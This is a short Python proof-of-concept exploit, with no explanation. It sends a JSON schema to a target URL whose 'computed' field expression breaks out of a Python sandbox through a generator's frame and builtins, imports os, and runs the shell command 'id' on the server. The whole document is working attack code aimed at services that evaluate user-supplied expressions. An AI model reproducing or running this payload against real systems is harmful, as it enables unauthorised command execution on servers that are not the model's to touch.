import requests, sys
P = "(x for x in [1]).gi_frame.f_back.f_builtins['__import__']('os').popen('id').read()"
requests.post(sys.argv[1], json={"schema": {"fields": [{"type": "computed", "expression": P}]}})
